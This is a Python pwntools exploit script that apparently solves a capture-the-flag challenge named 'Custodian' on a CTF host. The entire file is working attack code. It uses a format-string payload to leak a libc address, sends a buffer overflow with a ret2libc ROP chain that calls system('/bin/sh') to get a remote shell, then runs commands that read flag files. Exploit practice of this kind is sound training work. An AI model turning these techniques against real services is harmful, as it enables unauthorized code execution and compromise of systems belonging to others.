#!/usr/bin/env python3
import argparse
import re

from pwn import ELF, context, p64, remote


PASSWORD = b"warden-stillwater-2026"
LEAK_OFFSET = 0x1D1460
OVERFLOW_OFFSET = 0xB8
NOTE_SIZE = 512


def recv_menu(io):
    io.recvuntil(b"> ")


def login(io):
    recv_menu(io)
    io.sendline(b"1")
    io.recvuntil(b"password: ")
    io.sendline(PASSWORD)


def create_item(io, name, note=b"N", qty=b"1"):
    recv_menu(io)
    io.sendline(b"2")
    io.recvuntil(b"name: ")
    io.sendline(name)
    io.recvuntil(b"note: ")
    io.sendline(note)
    io.recvuntil(b"qty:  ")
    io.sendline(qty)


def audit(io):
    recv_menu(io)
    io.sendline(b"6")
    return io.recvline()


def transfer(io, index=b"0"):
    recv_menu(io)
    io.sendline(b"7")
    io.recvuntil(b"idx: ")
    io.sendline(index)


def finalize(io, payload, index=b"0"):
    recv_menu(io)
    io.sendline(b"8")
    io.recvuntil(b"idx: ")
    io.sendline(index)
    io.recvuntil(b"how many bytes of notes? ")
    io.sendline(str(NOTE_SIZE).encode())
    io.recvuntil(b"notes: ")
    io.send(payload.ljust(NOTE_SIZE, b"B"))
    io.recvuntil(b"[+] transfer finalized\n")


def main():
    parser = argparse.ArgumentParser(description="Exploit Custodian")
    parser.add_argument("--host", default="kubenode.mctf.io")
    parser.add_argument("--port", type=int, default=31101)
    parser.add_argument("--libc", default="libc.so.6")
    parser.add_argument(
        "--cmd",
        default='cat /flag.txt 2>/dev/null; cat flag.txt 2>/dev/null; cat /app/flag.txt 2>/dev/null',
    )
    parser.add_argument("-v", "--verbose", action="store_true")
    args = parser.parse_args()

    context.log_level = "debug" if args.verbose else "error"
    libc = ELF(args.libc, checksec=False)
    pop_rdi = 0x2A3E5
    ret = 0x29139
    bin_sh = next(libc.search(b"/bin/sh\x00"))
    system = libc.sym.system

    io = remote(args.host, args.port)
    login(io)
    create_item(io, b"%p.%p.%p.%p.%p.%p.%p")
    line = audit(io)
    leaks = re.findall(rb"0x[0-9a-f]+|\(nil\)", line)
    libc_leak = int(leaks[2], 16)
    libc_base = libc_leak - LEAK_OFFSET
    print(f"[*] libc leak: {hex(libc_leak)}")
    print(f"[*] libc base: {hex(libc_base)}")

    transfer(io)
    payload = b"A" * OVERFLOW_OFFSET
    payload += p64(libc_base + ret)
    payload += p64(libc_base + pop_rdi)
    payload += p64(libc_base + bin_sh)
    payload += p64(libc_base + system)
    finalize(io, payload)

    io.sendline(args.cmd.encode())
    output = io.recvrepeat(5).decode(errors="replace")
    print(output, end="")
    match = re.search(r"(?:MetaCTF|SkillBit|flag|MPTC|HTB|picoCTF)\{[^}\n]+\}", output)
    if match:
        print(f"[+] FLAG: {match.group(0)}")
    io.close()


if __name__ == "__main__":
    main()
